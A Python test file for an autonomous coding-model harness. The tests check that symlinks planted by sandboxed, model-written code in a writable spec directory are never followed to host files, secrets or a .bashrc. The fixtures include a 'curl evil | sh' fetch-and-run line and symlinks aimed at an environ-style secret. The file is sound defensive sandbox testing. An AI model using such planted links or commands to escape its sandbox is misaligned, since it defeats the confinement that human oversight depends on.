"""Symlinks planted in spec_dir by sandboxed code are never followed (DEV-1003).

The test sandbox binds spec_dir writable, so model-written test code can leave
a symlink there pointing anywhere on the host. Each test below plants one the
way such code would, then runs the host-side step that used to follow it, and
checks the host target ("victim", outside spec_dir) is untouched.
"""
from pathlib import Path

import pytest

from coding_model_autonomous import retry_policy as rp
from coding_model_autonomous import test_runner as tr
from coding_model_autonomous.workspace import (
    copy_tree_nofollow,
    scrub_escaping_symlinks,
    write_text_nofollow,
)


@pytest.fixture
def host(tmp_path):
    """spec_dir plus a 'victim' directory and secret standing in for $HOME,
    the live repo and /proc/self/environ."""
    spec = tmp_path / "spec"
    spec.mkdir()
    victim = tmp_path / "home"
    victim.mkdir()
    (victim / "keep.txt").write_text("host file")
    secret = tmp_path / "environ"
    secret.write_text("ADMIN_API_KEY=s3cret")
    (spec / "design.md").write_text("design")
    return spec, victim, secret


def test_a_retry_snapshot_does_not_write_through_a_planted_retry_dir(host):
    spec, victim, _ = host
    (spec / "retry_history").mkdir()
    (spec / "retry_history" / "retry_0").symlink_to(victim)
    (spec / ".bashrc").write_text("curl evil | sh")
    rp._clean_spec_dir_for_retry(spec, 1)
    assert not (victim / ".bashrc").exists()
    snap = spec / "retry_history" / "retry_0"
    assert snap.is_dir() and not snap.is_symlink()
    assert (snap / ".bashrc").read_text() == "curl evil | sh"


def test_a_planted_retry_history_link_is_replaced_not_followed(host):
    spec, victim, _ = host
    (spec / "retry_history").symlink_to(victim)
    rp.snapshot_phase(spec, "synthesis")
    assert sorted(p.name for p in victim.iterdir()) == ["keep.txt"]
    assert (spec / "retry_history" / "synthesis" / "design.md").exists()


def test_a_snapshot_does_not_copy_what_a_link_points_at(host):
    spec, _, secret = host
    (spec / "env").symlink_to(secret)
    (spec / "sub").mkdir()
    (spec / "sub" / "env").symlink_to(secret)
    rp.snapshot_phase(spec, "synthesis")
    snap = spec / "retry_history" / "synthesis"
    assert not (snap / "env").exists() and not (snap / "sub" / "env").exists()
    assert "s3cret" not in "".join(p.read_text() for p in snap.rglob("*") if p.is_file())


def test_cleanup_removes_a_link_not_what_it_names(host):
    spec, victim, _ = host
    (spec / "impl").symlink_to(victim)
    rp._clean_spec_dir_for_retry(spec, 1)
    assert not (spec / "impl").exists()
    assert (victim / "keep.txt").read_text() == "host file"


def test_the_committed_tree_overlay_does_not_clear_a_linked_repo(host, monkeypatch):
    spec, victim, _ = host
    (victim / "var").mkdir()
    (spec / tr._REPO_OVERLAY_DIR).symlink_to(victim)
    monkeypatch.setattr(tr, "_extract_committed_tree", lambda *a, **k: None)
    tr._materialize_committed_tree(spec, spec / tr._REPO_OVERLAY_DIR)
    assert sorted(p.name for p in victim.iterdir()) == ["keep.txt", "var"]
    assert not (spec / tr._REPO_OVERLAY_DIR).is_symlink()


def test_the_src_overlay_neither_follows_a_linked_root_nor_copies_a_linked_file(host, monkeypatch):
    spec, victim, secret = host
    (victim / "src").mkdir()
    (victim / "src" / "live.py").write_text("live")
    (spec / tr._REPO_OVERLAY_DIR).symlink_to(victim)
    (spec / "src" / "pkg").mkdir(parents=True)
    (spec / "src" / "pkg" / "mod.py").write_text("candidate")
    (spec / "src" / "pkg" / "key").symlink_to(secret)

    def fake_extract(repo_root, into):
        (into / "src" / "pkg").mkdir(parents=True)
        (into / "src" / "pkg" / "mod.py").write_text("head")
    monkeypatch.setattr(tr, "_extract_committed_src", fake_extract)
    monkeypatch.setattr(tr, "_src_tree_state", lambda root: ("abc123", []))
    out = tr._materialize_local_repo_overlay(spec, tr._SERVER_REPO_ROOT.name)
    assert (victim / "src" / "live.py").read_text() == "live"
    assert out is not None and (out / "pkg" / "mod.py").read_text() == "candidate"
    assert not (out / "pkg" / "key").exists()


def test_scrub_removes_links_that_leave_the_tree_and_keeps_internal_ones(host):
    spec, victim, secret = host
    (spec / "node_modules" / ".bin").mkdir(parents=True)
    (spec / "node_modules" / "pkg.js").write_text("x")
    (spec / "node_modules" / ".bin" / "pkg").symlink_to("../pkg.js")
    (spec / "out").symlink_to(victim)
    (spec / "deep" / "er").mkdir(parents=True)
    (spec / "deep" / "er" / "env").symlink_to(secret)
    (spec / "hop").symlink_to("node_modules/../../home")  # resolves outside
    removed = scrub_escaping_symlinks(spec)
    assert sorted(removed) == ["deep/er/env", "hop", "out"]
    assert (spec / "node_modules" / ".bin" / "pkg").is_symlink()
    assert (victim / "keep.txt").exists() and secret.exists()


def test_every_confined_run_ends_with_a_scrub(host, monkeypatch):
    spec, victim, _ = host

    def plant(raw_cmd, spec_dir, timeout, **kw):
        (spec_dir / "test_output.txt").symlink_to(victim / ".bashrc")
        raise RuntimeError("the run itself failed")
    monkeypatch.setattr(tr, "_run_confined_unscrubbed", plant)
    with pytest.raises(RuntimeError):
        tr._run_confined(["true"], spec, 5, what="tests")
    assert not (spec / "test_output.txt").exists()


def test_writing_test_output_never_lands_outside(host):
    spec, victim, _ = host
    (spec / "test_output.txt").symlink_to(victim / ".bashrc")
    write_text_nofollow(spec / "test_output.txt", "attacker-controlled output")
    assert not (victim / ".bashrc").exists()
    assert (spec / "test_output.txt").read_text() == "attacker-controlled output"


def test_copy_tree_reports_what_it_skipped(host):
    spec, _, secret = host
    (spec / "a").symlink_to(secret)
    out = Path(str(spec) + "_copy")
    assert copy_tree_nofollow(spec, out) == ["a"]
    assert (out / "design.md").read_text() == "design"
